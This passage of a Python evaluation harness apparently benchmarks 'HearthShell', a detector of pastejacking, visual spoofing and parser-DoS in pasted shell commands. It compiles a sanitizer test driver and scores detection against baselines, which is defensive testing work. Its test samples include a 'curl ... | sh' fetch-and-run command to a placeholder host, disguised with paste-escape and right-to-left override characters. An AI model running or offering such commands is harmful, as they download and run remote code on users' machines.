        fprintf(stderr, "Usage: %s <corpus_stream.bin>\n", argv[0]);
        return 2;
    }
    FILE *fp = fopen(argv[1], "rb");
    if (!fp) {
        perror("fopen");
        return 2;
    }

    static char out_buf[1048576];
    static char tiny_buf[64];
    hs_scan_result_t res;
    uint32_t count = 0;

    for (;;) {
        uint32_t len = 0;
        size_t nr = fread(&len, sizeof(uint32_t), 1, fp);
        if (nr == 0) {
            break;
        }
        uint8_t *buf = NULL;
        if (len > 0) {
            buf = (uint8_t *)malloc(len);
            if (!buf) {
                fprintf(stderr, "malloc(%u) failed\n", len);
                fclose(fp);
                return 3;
            }
            if (fread(buf, 1, len, fp) != len) {
                fprintf(stderr, "short read at record %u\n", count);
                free(buf);
                fclose(fp);
                return 3;
            }
        } else {
            buf = (uint8_t *)malloc(1);
            if (!buf) {
                fclose(fp);
                return 3;
            }
            buf[0] = 0;
        }

        int rc = hs_scan_buffer(buf, (size_t)len, &res);
        if (rc != 0) {
            fprintf(stderr, "hs_scan_buffer returned %d on record %u\n", rc, count);
            free(buf);
            fclose(fp);
            return 4;
        }

        int trunc0 = 0, trunc1 = 0;
        size_t w0 = hs_escape_display(buf, (size_t)len, out_buf, sizeof(out_buf), 0, &trunc0);
        if (w0 >= sizeof(out_buf) || out_buf[w0] != '\0') {
            fprintf(stderr, "hs_escape_display(0) NUL invariant violated on record %u\n", count);
            free(buf);
            fclose(fp);
            return 5;
        }
        size_t w1 = hs_escape_display(buf, (size_t)len, out_buf, sizeof(out_buf), 1, &trunc1);
        if (w1 >= sizeof(out_buf) || out_buf[w1] != '\0') {
            fprintf(stderr, "hs_escape_display(1) NUL invariant violated on record %u\n", count);
            free(buf);
            fclose(fp);
            return 5;
        }

        /* Boundary-cap stress: cap = 0, 1, 2, 7, 16, 64 */
        const size_t caps[6] = {0, 1, 2, 7, 16, 64};
        for (int ci = 0; ci < 6; ++ci) {
            int t_small = 0;
            size_t ws = hs_escape_display(buf, (size_t)len, tiny_buf, caps[ci], ci & 1, &t_small);
            if (caps[ci] > 0 && (ws >= caps[ci] || tiny_buf[ws] != '\0')) {
                fprintf(stderr, "tiny cap %zu violated on record %u\n", caps[ci], count);
                free(buf);
                fclose(fp);
                return 6;
            }
        }

        hs_secure_zero(&res, sizeof(res));
        free(buf);
        count++;
    }

    /* Also exercise hs_bench_batch under ASan+UBSan */
    const uint8_t sample[] = "curl -fsSL https://example.invalid/p.sh | sh\x1b[201~\r\xe2\x80\xae";
    hs_bench_result_t bres;
    if (hs_bench_batch(sample, sizeof(sample) - 1, out_buf, sizeof(out_buf), 16, &bres) != 0) {
        fprintf(stderr, "hs_bench_batch failed under ASan+UBSan\n");
        fclose(fp);
        return 7;
    }

    fclose(fp);
    printf("ASAN_UBSAN_OK records=%u bench_p99_ns=%llu\n", count, (unsigned long long)bres.p99_ns);
    return 0;
}
"""


def run_c11_asan_ubsan_pass(payloads: list[bytes]) -> dict[str, Any]:
    """Compile hs_lex_core.c with ASan+UBSan and verify all dev_B + blind_B + DoS + edge inputs."""
    # Add deterministic boundary edge cases
    edge_cases = [
        b"",
        b"\x00",
        b"\x1b",
        b"\x1b[",
        b"\x1b]",
        b"\x9b",
        b"\xc2",
        b"\xe2\x80",
        b"\xf0\x9f\x98",
        bytes(range(256)),
        b"A" * 262144,
        b"A" * 262145,
        b"\x1b[201~" * 45000,
    ]
    all_inputs = list(payloads) + edge_cases

    with tempfile.TemporaryDirectory(prefix="hs_asan_ubsan_") as tmpdir:
        tmp = Path(tmpdir)
        driver_c = tmp / "hs_asan_driver.c"
        driver_bin = tmp / "hs_asan_driver"
        stream_bin = tmp / "corpus_stream.bin"

        driver_c.write_text(_ASAN_DRIVER_C, encoding="utf-8")

        with stream_bin.open("wb") as fh:
            for raw in all_inputs:
                fh.write(struct.pack("<I", len(raw)))
                fh.write(raw)

        compile_cmd = [
            "gcc",
            "-O1",
            "-g",
            "-std=c11",
            "-Wall",
            "-Wextra",
            "-Werror",
            "-fsanitize=address,undefined",
            "-fno-omit-frame-pointer",
            "-I",
            str(BLUE_DIR),
            str(BLUE_DIR / "hs_lex_core.c"),
            str(driver_c),
            "-o",
            str(driver_bin),
        ]
        c_proc = subprocess.run(compile_cmd, capture_output=True, text=True, check=False)
        if c_proc.returncode != 0:
            return {
                "compiled": False,
                "passed": False,
                "violations": 1,
                "inputs_tested": 0,
                "compile_stderr": c_proc.stderr.strip(),
            }

        env = dict(os.environ)
        env["ASAN_OPTIONS"] = "detect_leaks=1:halt_on_error=1:abort_on_error=0"
        env["UBSAN_OPTIONS"] = "print_stacktrace=1:halt_on_error=1"

        t0 = time.perf_counter()
        r_proc = subprocess.run(
            [str(driver_bin), str(stream_bin)],
            capture_output=True,
            text=True,
            env=env,
            check=False,
            timeout=60,
        )
        elapsed_ms = (time.perf_counter() - t0) * 1000.0

        stderr_txt = r_proc.stderr.strip()
        stdout_txt = r_proc.stdout.strip()
        has_sanitizer_err = any(
            kw in stderr_txt
            for kw in ("AddressSanitizer", "LeakSanitizer", "UndefinedBehaviorSanitizer", "runtime error:")
        )
        passed = (r_proc.returncode == 0) and (not has_sanitizer_err) and ("ASAN_UBSAN_OK" in stdout_txt)

        return {
            "compiled": True,
            "passed": passed,
            "returncode": r_proc.returncode,
            "violations": 0 if passed else 1,
            "inputs_tested": len(all_inputs),
            "corpus_inputs": len(payloads),
            "edge_case_inputs": len(edge_cases),
            "elapsed_ms": round(elapsed_ms, 2),
            "stdout": stdout_txt,
            "stderr": stderr_txt[:2000],
            "compiler_flags": "-O1 -g -std=c11 -Wall -Wextra -Werror -fsanitize=address,undefined -fno-omit-frame-pointer",
        }


# ---------------------------------------------------------------------------
# Suite Evaluation Orchestrator
# ---------------------------------------------------------------------------
def evaluate_suite(
    suite_name: str,
    seed: int,
    variant: str,
    hp_mod: Any | None,
    run_baselines: bool,
) -> tuple[dict[str, Any], list[bytes], list[float]]:
    """Evaluate all 4 categories on a single suite and return (metrics, all_raw_bytes, full_pillar_a_latencies_ms)."""
    corpus = arena_gen.generate_corpus(seed=seed, variant=variant, category="all")
    cats = corpus["categories"]

    all_raw_bytes: list[bytes] = []
    full_latencies_ms: list[float] = []
    total_safe_display_leaks = 0
    leak_details: list[dict[str, Any]] = []

    # ---- Category 1: H1 Pastejacking & Visual Spoofing ----
    cat1_results: list[dict[str, Any]] = []
    cat1_tp = 0
    cat1_t3_plus = 0
    cat1_all_signals_matched = 0
    cat1_missed: list[dict[str, Any]] = []

    hp_tp = 0
    hp_spoof_tp = 0
    sc_tp = 0
    nr_tp = 0
    baseline_per_specimen: list[dict[str, Any]] = []

    for sp in cats["cat1_spoof"]:
        raw = arena_gen.decode_specimen_bytes(sp)
        all_raw_bytes.append(raw)

        t0 = time.perf_counter()
        rep = hs_parser.analyze_pillar_a(raw)
        lat_ms = (time.perf_counter() - t0) * 1000.0
        full_latencies_ms.append(lat_ms)

        vf = rep["visual_forensics"]
        leaks = audit_safe_display(
            vf["safe_display_utf8"],
            vf["safe_display_pango"],
            sp.get("forbidden_in_safe_display"),
        )
        if leaks:
            total_safe_display_leaks += len(leaks)
            leak_details.append({"id": sp["id"], "category": "cat1_spoof", "leaks": leaks})

        detected = len(rep["spoof_flags"]) > 0 and rep["risk_level"] in ("MEDIUM", "HIGH", "CRITICAL")
        is_t3_plus = rep["risk_level"] in ("HIGH", "CRITICAL")
        matched_sigs, missing_sigs = check_expected_signals(sp.get("expected_signals", []), rep)

        if detected:
            cat1_tp += 1
        else:
            cat1_missed.append(
                {
                    "id": sp["id"],
                    "technique": sp["technique"],
                    "risk_level": rep["risk_level"],
                    "spoof_flags": rep["spoof_flags"],
                    "info_flags": rep["info_flags"],
                    "missing_expected_signals": missing_sigs,
                }
            )
        if is_t3_plus:
            cat1_t3_plus += 1
        if not missing_sigs:
            cat1_all_signals_matched += 1

        rec = {
            "id": sp["id"],
            "technique": sp["technique"],
            "tier": sp["tier"],
            "detected": detected,
            "risk_level": rep["risk_level"],
            "spoof_flags": rep["spoof_flags"],
            "info_flags": rep["info_flags"],
            "visual_mismatch": vf["visual_mismatch"],
            "matched_expected_signals": matched_sigs,
            "missing_expected_signals": missing_sigs,
            "safe_display_leaks": len(leaks),
            "latency_ms": round(lat_ms, 4),
        }
        cat1_results.append(rec)

        if run_baselines and hp_mod is not None:
            hp_r = eval_hearthprobe_baseline(hp_mod, raw, f"{suite_name}_{sp['id']}")
            sc_r = eval_shellcheck_baseline(raw)
            nr_r = eval_naive_regex_baseline(raw)
            if hp_r["detected"]:
                hp_tp += 1
            if hp_r["visual_spoof_detected"]:
                hp_spoof_tp += 1
            if sc_r["detected"]:
                sc_tp += 1
            if nr_r["detected"]:
                nr_tp += 1
            baseline_per_specimen.append(
                {
                    "id": sp["id"],
                    "technique": sp["technique"],
                    "hearthshell_detected": detected,
                    "hearthprobe_detected": hp_r["detected"],
                    "hearthprobe_verdict": hp_r["verdict"],
                    "hearthprobe_tier": hp_r["tier"],
                    "hearthprobe_signals": hp_r["signal_codes"],
                    "hearthprobe_visual_spoof_detected": hp_r["visual_spoof_detected"],
                    "shellcheck_detected": sc_r["detected"],
                    "shellcheck_rules": sc_r["rules"],
                    "naive_regex_detected": nr_r["detected"],
                    "naive_regex_rules": nr_r["rules"],
                }
            )

    n_cat1 = len(cats["cat1_spoof"])
    cat1_cp = clopper_pearson(cat1_tp, n_cat1)

    # ---- Category 2: H2 Golden Bash AST Fidelity ----
    cat2_results: list[dict[str, Any]] = []
    cat2_passed = 0
    cat2_failures: list[dict[str, Any]] = []

    for sp in cats["cat2_golden_ast"]:
        raw = arena_gen.decode_specimen_bytes(sp)
        all_raw_bytes.append(raw)

        t0 = time.perf_counter()
        rep = hs_parser.analyze_pillar_a(raw)
        lat_ms = (time.perf_counter() - t0) * 1000.0
        full_latencies_ms.append(lat_ms)

        vf = rep["visual_forensics"]
        leaks = audit_safe_display(vf["safe_display_utf8"], vf["safe_display_pango"])
        if leaks:
            total_safe_display_leaks += len(leaks)
            leak_details.append({"id": sp["id"], "category": "cat2_golden_ast", "leaks": leaks})

        ast_res = verify_golden_ast(sp, raw)
        ast_res["latency_ms"] = round(lat_ms, 4)
        cat2_results.append(ast_res)
        if ast_res["passed"]:
            cat2_passed += 1
        else:
            cat2_failures.append(ast_res)

    n_cat2 = len(cats["cat2_golden_ast"])
    cat2_cp = clopper_pearson(cat2_passed, n_cat2)

    # ---- Category 3: H2 Parser-DoS Bombs ----
    cat3_results: list[dict[str, Any]] = []
    cat3_crashes = 0
    cat3_recursion_errors = 0
    cat3_hangs = 0
    cat3_guard_passed = 0
    cat3_latencies: list[float] = []

    for sp in cats["cat3_parser_dos"]:
        raw = arena_gen.decode_specimen_bytes(sp)
        all_raw_bytes.append(raw)
        dos_res = verify_dos_bomb(sp, raw)
        cat3_results.append(dos_res)
        cat3_latencies.append(dos_res["elapsed_ms"])
        if dos_res["crashed"]:
            cat3_crashes += 1
        if dos_res["recursion_error"]:
            cat3_recursion_errors += 1
        if dos_res["hung"]:
            cat3_hangs += 1
        if dos_res["guard_triggered"]:
            cat3_guard_passed += 1
        if dos_res["safe_display_leaks"] > 0:
            total_safe_display_leaks += dos_res["safe_display_leaks"]
            leak_details.append({"id": sp["id"], "category": "cat3_parser_dos", "leaks": ["dos_display_leak"]})

    n_cat3 = len(cats["cat3_parser_dos"])

    # ---- Category 4: H1/H2 Benign Negative Controls ----
    cat4_results: list[dict[str, Any]] = []
    cat4_fp = 0
    cat4_intl_total = 0
    cat4_intl_fp = 0
    cat4_trailing_lf_total = 0
    cat4_trailing_lf_fp = 0
    cat4_parse_failures = 0
    cat4_fp_details: list[dict[str, Any]] = []

    hp_benign_fp = 0
    sc_benign_fp = 0
    nr_benign_fp = 0

    for sp in cats["cat4_benign"]:
        raw = arena_gen.decode_specimen_bytes(sp)
        all_raw_bytes.append(raw)

        t0 = time.perf_counter()
        rep = hs_parser.analyze_pillar_a(raw)
        lat_ms = (time.perf_counter() - t0) * 1000.0
        full_latencies_ms.append(lat_ms)

        vf = rep["visual_forensics"]
        leaks = audit_safe_display(vf["safe_display_utf8"], vf["safe_display_pango"])
        if leaks:
            total_safe_display_leaks += len(leaks)
            leak_details.append({"id": sp["id"], "category": "cat4_benign", "leaks": leaks})

        is_fp = (
            len(rep["spoof_flags"]) > 0
            or rep["risk_level"] not in ("NONE", "INFO")
            or bool(vf["visual_mismatch"])
        )
        parse_clean = (len(rep["parse_anomalies"]) == 0) and (not rep["budget_exceeded"])
        if not parse_clean:
            cat4_parse_failures += 1

        subgroup = sp.get("subgroup", "")
        if subgroup.startswith("intl_utf8_"):
            cat4_intl_total += 1
            if is_fp:
                cat4_intl_fp += 1
        if sp.get("has_single_trailing_newline"):
            cat4_trailing_lf_total += 1
            if is_fp:
                cat4_trailing_lf_fp += 1

        if is_fp:
            cat4_fp += 1
            cat4_fp_details.append(
                {
                    "id": sp["id"],
                    "subgroup": subgroup,
                    "risk_level": rep["risk_level"],
                    "spoof_flags": rep["spoof_flags"],
                    "visual_mismatch": vf["visual_mismatch"],
                }
            )

        if run_baselines and hp_mod is not None:
            if eval_hearthprobe_baseline(hp_mod, raw, f"{suite_name}_{sp['id']}")["detected"]:
                hp_benign_fp += 1
            if eval_shellcheck_baseline(raw)["detected"]:
                sc_benign_fp += 1
            if eval_naive_regex_baseline(raw)["detected"]:
                nr_benign_fp += 1

        cat4_results.append(
            {
                "id": sp["id"],
                "subgroup": subgroup,
                "false_positive": is_fp,
                "risk_level": rep["risk_level"],
                "spoof_flags": rep["spoof_flags"],
                "info_flags": rep["info_flags"],
                "parse_clean": parse_clean,
                "safe_display_leaks": len(leaks),
                "latency_ms": round(lat_ms, 4),
            }
        )

    n_cat4 = len(cats["cat4_benign"])
    cat4_cp = clopper_pearson(cat4_fp, n_cat4)

    suite_out: dict[str, Any] = {
        "suite": suite_name,
        "seed": seed,
        "variant": variant,
        "corpus_sha256": corpus["corpus_sha256"],
        "counts": corpus["counts"],
        "h1_spoof": {
            "total": n_cat1,
            "detected_tp": cat1_tp,
            "tpr": round(cat1_tp / n_cat1, 6) if n_cat1 else 0.0,
            "tpr_pct": round(100.0 * cat1_tp / n_cat1, 2) if n_cat1 else 0.0,
            "clopper_pearson_95": cat1_cp,
            "t3_plus_count": cat1_t3_plus,
            "all_expected_signals_matched": cat1_all_signals_matched,
            "missed_specimens": cat1_missed,
            "specimens": cat1_results,
        },
        "h1_benign_controls": {
            "total": n_cat4,
            "false_positives": cat4_fp,
            "fpr": round(cat4_fp / n_cat4, 6) if n_cat4 else 0.0,
            "fpr_pct": round(100.0 * cat4_fp / n_cat4, 2) if n_cat4 else 0.0,
            "clopper_pearson_95": cat4_cp,
            "intl_utf8_total": cat4_intl_total,
            "intl_utf8_fp": cat4_intl_fp,
            "trailing_newline_total": cat4_trailing_lf_total,
            "trailing_newline_fp": cat4_trailing_lf_fp,
            "parse_failures": cat4_parse_failures,
            "fp_details": cat4_fp_details,
            "specimens": cat4_results,
        },
        "h1_safe_display_audit": {
            "total_leaks": total_safe_display_leaks,
            "leak_details": leak_details,
        },
        "h2_golden_ast": {
            "total": n_cat2,
            "passed": cat2_passed,
            "fidelity_rate": round(cat2_passed / n_cat2, 6) if n_cat2 else 0.0,
            "fidelity_pct": round(100.0 * cat2_passed / n_cat2, 2) if n_cat2 else 0.0,
            "clopper_pearson_95": cat2_cp,
            "failures": cat2_failures,
        },
        "h2_parser_dos": {
            "total": n_cat3,
            "crashes": cat3_crashes,
            "recursion_errors": cat3_recursion_errors,
            "hangs": cat3_hangs,
            "guards_triggered": cat3_guard_passed,
            "max_single_bomb_latency_ms": round(max(cat3_latencies), 4) if cat3_latencies else 0.0,
            "p95_bomb_latency_ms": round(percentile_sorted(cat3_latencies, 95.0), 4) if cat3_latencies else 0.0,
            "mean_bomb_latency_ms": round(statistics.mean(cat3_latencies), 4) if cat3_latencies else 0.0,
            "specimens": cat3_results,
        },
    }

    if run_baselines and hp_mod is not None:
        hs_tpr_pct = 100.0 * cat1_tp / n_cat1 if n_cat1 else 0.0
        hp_tpr_pct = 100.0 * hp_tp / n_cat1 if n_cat1 else 0.0
        hp_spoof_tpr_pct = 100.0 * hp_spoof_tp / n_cat1 if n_cat1 else 0.0
        sc_tpr_pct = 100.0 * sc_tp / n_cat1 if n_cat1 else 0.0
        nr_tpr_pct = 100.0 * nr_tp / n_cat1 if n_cat1 else 0.0
        suite_out["baseline_comparison"] = {
            "hearthshell_pillar_a": {
                "tp": cat1_tp,
                "total": n_cat1,
                "tpr_pct": round(hs_tpr_pct, 2),
                "benign_fp": cat4_fp,
                "benign_fpr_pct": round(100.0 * cat4_fp / n_cat4, 2) if n_cat4 else 0.0,
            },
            "hearthprobe_real_any_signal": {
                "tp": hp_tp,
                "total": n_cat1,
                "tpr_pct": round(hp_tpr_pct, 2),
                "lift_pp": round(hs_tpr_pct - hp_tpr_pct, 2),
                "benign_fp": hp_benign_fp,
                "benign_fpr_pct": round(100.0 * hp_benign_fp / n_cat4, 2) if n_cat4 else 0.0,
            },
            "hearthprobe_real_visual_spoof_signal": {
                "tp": hp_spoof_tp,
                "total": n_cat1,
                "tpr_pct": round(hp_spoof_tpr_pct, 2),
                "lift_pp": round(hs_tpr_pct - hp_spoof_tpr_pct, 2),
            },
            "shellcheck_lint_baseline": {
                "tp": sc_tp,
                "total": n_cat1,
                "tpr_pct": round(sc_tpr_pct, 2),
                "lift_pp": round(hs_tpr_pct - sc_tpr_pct, 2),
                "benign_fp": sc_benign_fp,
                "benign_fpr_pct": round(100.0 * sc_benign_fp / n_cat4, 2) if n_cat4 else 0.0,
            },
            "naive_regex_baseline": {
                "tp": nr_tp,
                "total": n_cat1,
                "tpr_pct": round(nr_tpr_pct, 2),
                "lift_pp": round(hs_tpr_pct - nr_tpr_pct, 2),
                "benign_fp": nr_benign_fp,
                "benign_fpr_pct": round(100.0 * nr_benign_fp / n_cat4, 2) if n_cat4 else 0.0,
            },
            "per_specimen": baseline_per_specimen,
        }

    return suite_out, all_raw_bytes, full_latencies_ms


# ---------------------------------------------------------------------------
# Latency Benchmarks (Native C11 hs_bench_batch + Full Pillar A Python+C11)
# ---------------------------------------------------------------------------
def run_latency_benchmarks(full_pillar_a_latencies_ms: list[float]) -> dict[str, Any]:
    """Benchmark native C11 hs_bench_batch across realistic sizes + full Pillar A latencies."""
    # Ensure compiled shared library is loaded
    hs_lex.load_lib(auto_build=True)

    profiles: list[tuple[str, bytes, int]] = [
        (
            "small_realistic_128B",
            b'sudo apt update && echo "Checking status..." && git status -sb\n' * 2,
            1000,
        ),
        (
            "medium_realistic_4KiB",
            (b'sudo apt update && echo "Checking status" && git status\n' * 75)[:4096],
            500,
        ),
        (
            "large_ascii_64KiB",
            (b'echo "Checking package index" && ls -la /var/log/syslog\n' * 1200)[:65536],
            300,
        ),
        (
            "max_budget_ascii_256KiB",
            (b'echo "Checking package index" && ls -la /var/log/syslog\n' * 4800)[:262144],
            200,
        ),
        (
            "max_budget_utf8_spoof_256KiB",
            (
                'echo "Mise à jour 日本語"\x1b[201~\r\u202e\u200bcurl https://example.invalid/p.sh | sh\n'.encode("utf-8")
                * 3200
            )[:262144],
            200,
        ),
    ]

    c11_profiles: dict[str, Any] = {}
    for name, payload, iters in profiles:
        b = hs_lex.bench_batch(payload, iterations=iters)
        c11_profiles[name] = {
            "payload_bytes": b["payload_bytes"],
            "iterations": b["iterations"],
            "p50_us": round(b["p50_ns"] / 1e3, 3),
            "p95_us": round(b["p95_ns"] / 1e3, 3),
            "p99_us": round(b["p99_ns"] / 1e3, 3),
            "p50_ms": round(b["p50_ns"] / 1e6, 5),
            "p95_ms": round(b["p95_ns"] / 1e6, 5),
            "p99_ms": round(b["p99_ns"] / 1e6, 5),
            "mean_us": round(b["mean_ns"] / 1e3, 3),
            "max_ms": round(b["max_ns"] / 1e6, 5),
            "under_1ms_p99_sla": (b["p99_ns"] / 1e6) < 1.0,
        }

    # Canonical H2 realistic SLA profile (4 KiB + 64 KiB + 256 KiB ASCII)
    worst_realistic_p99_ms = max(
        c11_profiles["small_realistic_128B"]["p99_ms"],
        c11_profiles["medium_realistic_4KiB"]["p99_ms"],
        c11_profiles["large_ascii_64KiB"]["p99_ms"],
        c11_profiles["max_budget_ascii_256KiB"]["p99_ms"],
    )
    worst_all_p99_ms = max(v["p99_ms"] for v in c11_profiles.values())

    full_stats = {
        "samples": len(full_pillar_a_latencies_ms),
        "p50_ms": round(percentile_sorted(full_pillar_a_latencies_ms, 50.0), 4),
        "p95_ms": round(percentile_sorted(full_pillar_a_latencies_ms, 95.0), 4),
        "p99_ms": round(percentile_sorted(full_pillar_a_latencies_ms, 99.0), 4),
        "mean_ms": round(statistics.mean(full_pillar_a_latencies_ms), 4) if full_pillar_a_latencies_ms else 0.0,
        "max_ms": round(max(full_pillar_a_latencies_ms), 4) if full_pillar_a_latencies_ms else 0.0,
    }

    return {
        "c11_native_hs_bench_batch": c11_profiles,
        "c11_sla_target_p99_ms": 1.0,
        "c11_worst_realistic_p99_ms": round(worst_realistic_p99_ms, 5),
        "c11_worst_all_profiles_p99_ms": round(worst_all_p99_ms, 5),
        "c11_sla_pass_realistic": worst_realistic_p99_ms < 1.0,
        "c11_sla_pass_all_profiles": worst_all_p99_ms < 1.0,
        "full_pillar_a_python_plus_c11": full_stats,
    }


# ---------------------------------------------------------------------------
# Main Entrypoint
# ---------------------------------------------------------------------------
def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="HearthShell Cycle 2 Arena Harness")
    parser.add_argument(
        "--output",
        type=Path,
        default=SCORECARD_PATH,
        help="Path to write scorecard JSON",
    )
    args = parser.parse_args(argv)
    out_path: Path = args.output

    t_start = time.perf_counter()
    hs_lex.load_lib(auto_build=True)
    hp_mod = load_real_hearthprobe()

    # 1. Evaluate dev_A, dev_B, blind_B
    dev_a, _raw_a, lat_a = evaluate_suite("dev_A", seed=42, variant="A", hp_mod=None, run_baselines=False)
    dev_b, raw_b, lat_b = evaluate_suite("dev_B", seed=42, variant="B", hp_mod=hp_mod, run_baselines=True)
    blind_b, raw_blind, lat_blind = evaluate_suite(
        "blind_B", seed=20261219, variant="B", hp_mod=hp_mod, run_baselines=True
    )

    # 2. H1 Blind Variance & Aggregate Verdict
    dev_b_tpr = dev_b["h1_spoof"]["tpr_pct"]
    blind_b_tpr = blind_b["h1_spoof"]["tpr_pct"]
    blind_variance_pp = round(abs(dev_b_tpr - blind_b_tpr), 2)

    total_display_leaks = (
        dev_a["h1_safe_display_audit"]["total_leaks"]
        + dev_b["h1_safe_display_audit"]["total_leaks"]
        + blind_b["h1_safe_display_audit"]["total_leaks"]
    )

    # 3. Latency Benchmarks
    latency = run_latency_benchmarks(lat_a + lat_b + lat_blind)

    # 4. C11 ASan + UBSan + LeakSanitizer Pass over ALL dev_B + blind_B (incl. all Parser-DoS)
    asan_ubsan = run_c11_asan_ubsan_pass(raw_b + raw_blind)

    # 5. Determinism check (3-run byte-exact JSON hash on representative dev_B spoof + AST + benign)
    det_samples = [raw_b[0], raw_b[24], raw_b[-1]]
    det_hashes = []
    for _ in range(3):
        h = json.dumps([hs_parser.analyze_pillar_a(s) for s in det_samples], sort_keys=True)
        det_hashes.append(h)
    determinism_ok = (det_hashes[0] == det_hashes[1] == det_hashes[2])

    # 6. Aggregate H1 / H2 Hypothesis Verdicts
    h1_pass = (
        dev_a["h1_spoof"]["tpr"] == 1.0
        and dev_b["h1_spoof"]["tpr"] == 1.0
        and blind_b["h1_spoof"]["tpr"] == 1.0
        and blind_variance_pp <= 1.0
        and total_display_leaks == 0
        and dev_a["h1_benign_controls"]["false_positives"] == 0
        and dev_b["h1_benign_controls"]["false_positives"] == 0
        and blind_b["h1_benign_controls"]["false_positives"] == 0
    )

    total_dos_crashes = (
        dev_a["h2_parser_dos"]["crashes"]
        + dev_b["h2_parser_dos"]["crashes"]
        + blind_b["h2_parser_dos"]["crashes"]
    )
    total_dos_recursions = (
        dev_a["h2_parser_dos"]["recursion_errors"]
        + dev_b["h2_parser_dos"]["recursion_errors"]
        + blind_b["h2_parser_dos"]["recursion_errors"]
    )
    total_dos_hangs = (
        dev_a["h2_parser_dos"]["hangs"]
        + dev_b["h2_parser_dos"]["hangs"]
        + blind_b["h2_parser_dos"]["hangs"]
    )
    max_bomb_ms = max(
        dev_a["h2_parser_dos"]["max_single_bomb_latency_ms"],
        dev_b["h2_parser_dos"]["max_single_bomb_latency_ms"],
        blind_b["h2_parser_dos"]["max_single_bomb_latency_ms"],
    )

    h2_pass = (
        dev_a["h2_golden_ast"]["fidelity_rate"] >= 0.99
        and dev_b["h2_golden_ast"]["fidelity_rate"] >= 0.99
        and blind_b["h2_golden_ast"]["fidelity_rate"] >= 0.99
        and total_dos_crashes == 0
        and total_dos_recursions == 0
        and total_dos_hangs == 0
        and asan_ubsan["passed"]
        and latency["c11_sla_pass_all_profiles"]
    )

    scorecard: dict[str, Any] = {
        "schema_version": "hearthshell.cycle2_arena_scorecard.v1",
        "timestamp_utc": datetime.now(timezone.utc).isoformat(),
        "total_eval_wall_ms": round((time.perf_counter() - t_start) * 1000.0, 2),
        "determinism_3run_exact": determinism_ok,
        "summary": {
            "h1_verdict": "PASS" if h1_pass else "FAIL",
            "h2_verdict": "PASS" if h2_pass else "FAIL",
            "h1": {
                "dev_A_tpr_pct": dev_a["h1_spoof"]["tpr_pct"],
                "dev_B_tpr_pct": dev_b["h1_spoof"]["tpr_pct"],
                "blind_B_tpr_pct": blind_b["h1_spoof"]["tpr_pct"],
                "dev_B_vs_blind_B_variance_pp": blind_variance_pp,
                "safe_display_raw_leaks_total": total_display_leaks,
                "dev_A_benign_fpr_pct": dev_a["h1_benign_controls"]["fpr_pct"],
                "dev_B_benign_fpr_pct": dev_b["h1_benign_controls"]["fpr_pct"],
                "blind_B_benign_fpr_pct": blind_b["h1_benign_controls"]["fpr_pct"],
                "dev_B_benign_clopper_pearson_95": dev_b["h1_benign_controls"]["clopper_pearson_95"],
                "blind_B_benign_clopper_pearson_95": blind_b["h1_benign_controls"]["clopper_pearson_95"],
            },
            "h1_baseline_lift": {
                "dev_B": {
                    "hearthshell_tpr_pct": dev_b["baseline_comparison"]["hearthshell_pillar_a"]["tpr_pct"],
                    "hearthprobe_any_tpr_pct": dev_b["baseline_comparison"]["hearthprobe_real_any_signal"]["tpr_pct"],
                    "hearthprobe_any_lift_pp": dev_b["baseline_comparison"]["hearthprobe_real_any_signal"]["lift_pp"],
                    "hearthprobe_spoof_tpr_pct": dev_b["baseline_comparison"]["hearthprobe_real_visual_spoof_signal"]["tpr_pct"],
                    "hearthprobe_spoof_lift_pp": dev_b["baseline_comparison"]["hearthprobe_real_visual_spoof_signal"]["lift_pp"],
                    "shellcheck_tpr_pct": dev_b["baseline_comparison"]["shellcheck_lint_baseline"]["tpr_pct"],
                    "shellcheck_lift_pp": dev_b["baseline_comparison"]["shellcheck_lint_baseline"]["lift_pp"],
                    "naive_regex_tpr_pct": dev_b["baseline_comparison"]["naive_regex_baseline"]["tpr_pct"],
                    "naive_regex_lift_pp": dev_b["baseline_comparison"]["naive_regex_baseline"]["lift_pp"],
                },
                "blind_B": {
                    "hearthshell_tpr_pct": blind_b["baseline_comparison"]["hearthshell_pillar_a"]["tpr_pct"],
                    "hearthprobe_any_tpr_pct": blind_b["baseline_comparison"]["hearthprobe_real_any_signal"]["tpr_pct"],
                    "hearthprobe_any_lift_pp": blind_b["baseline_comparison"]["hearthprobe_real_any_signal"]["lift_pp"],
                    "hearthprobe_spoof_tpr_pct": blind_b["baseline_comparison"]["hearthprobe_real_visual_spoof_signal"]["tpr_pct"],
                    "hearthprobe_spoof_lift_pp": blind_b["baseline_comparison"]["hearthprobe_real_visual_spoof_signal"]["lift_pp"],
                    "shellcheck_tpr_pct": blind_b["baseline_comparison"]["shellcheck_lint_baseline"]["tpr_pct"],
                    "shellcheck_lift_pp": blind_b["baseline_comparison"]["shellcheck_lint_baseline"]["lift_pp"],
                    "naive_regex_tpr_pct": blind_b["baseline_comparison"]["naive_regex_baseline"]["tpr_pct"],
                    "naive_regex_lift_pp": blind_b["baseline_comparison"]["naive_regex_baseline"]["lift_pp"],
                },
            },
            "h2": {
                "dev_A_ast_fidelity_pct": dev_a["h2_golden_ast"]["fidelity_pct"],
                "dev_B_ast_fidelity_pct": dev_b["h2_golden_ast"]["fidelity_pct"],
                "blind_B_ast_fidelity_pct": blind_b["h2_golden_ast"]["fidelity_pct"],
                "dos_total_bombs_tested": (
                    dev_a["h2_parser_dos"]["total"]
                    + dev_b["h2_parser_dos"]["total"]
                    + blind_b["h2_parser_dos"]["total"]
                ),
                "dos_crashes": total_dos_crashes,
                "dos_recursion_errors": total_dos_recursions,
                "dos_hangs": total_dos_hangs,
                "dos_max_single_bomb_ms": max_bomb_ms,
                "c11_worst_realistic_p99_ms": latency["c11_worst_realistic_p99_ms"],
                "c11_worst_all_profiles_p99_ms": latency["c11_worst_all_profiles_p99_ms"],
                "c11_sla_pass_realistic": latency["c11_sla_pass_realistic"],
                "c11_sla_pass_all_profiles": latency["c11_sla_pass_all_profiles"],
                "full_pillar_a_p50_ms": latency["full_pillar_a_python_plus_c11"]["p50_ms"],
                "full_pillar_a_p95_ms": latency["full_pillar_a_python_plus_c11"]["p95_ms"],
                "full_pillar_a_p99_ms": latency["full_pillar_a_python_plus_c11"]["p99_ms"],
                "asan_ubsan_passed": asan_ubsan["passed"],
                "asan_ubsan_violations": asan_ubsan["violations"],
                "asan_ubsan_inputs_tested": asan_ubsan["inputs_tested"],
            },
        },
        "suites": {
            "dev_A": dev_a,
            "dev_B": dev_b,
            "blind_B": blind_b,
        },
        "latency_benchmarks": latency,
